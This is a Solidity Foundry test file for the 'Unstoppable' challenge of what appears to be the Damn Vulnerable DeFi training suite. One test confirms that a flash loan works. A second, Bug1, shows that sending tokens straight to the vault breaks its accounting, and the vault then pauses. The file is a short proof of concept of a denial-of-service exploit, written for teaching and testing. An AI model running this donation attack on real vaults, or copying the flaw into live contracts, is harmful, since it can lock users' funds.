// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {UnstoppableVault} from "../../src/unstoppable/UnstoppableVault.sol";
import {UnstoppableMonitor} from
    "../../src/unstoppable/UnstoppableMonitor.sol";

contract Loans is Test {
    DamnValuableToken token;
    UnstoppableVault vault;
    UnstoppableMonitor monitor;

    function setUp() public {
        token = new DamnValuableToken();
        vault = new UnstoppableVault(token, address(this), address(this));
        token.approve(address(vault), 1_000_000e18);
        vault.deposit(1_000_000e18, address(this));
        monitor = new UnstoppableMonitor(address(vault));
        vault.transferOwnership(address(monitor));
    }

    function test_healthyLoan() public {
        monitor.checkFlashLoan(100e18);
        assertFalse(vault.paused(), "the vault still works");
    }
}
contract Bug1 is Loans {
    function test_oneTransferStopsLoans() public {
        token.transfer(address(vault), 10e18);   // a gift, not a deposit
        monitor.checkFlashLoan(100e18);
        assertTrue(vault.paused(), "the vault is paused");
    }
}
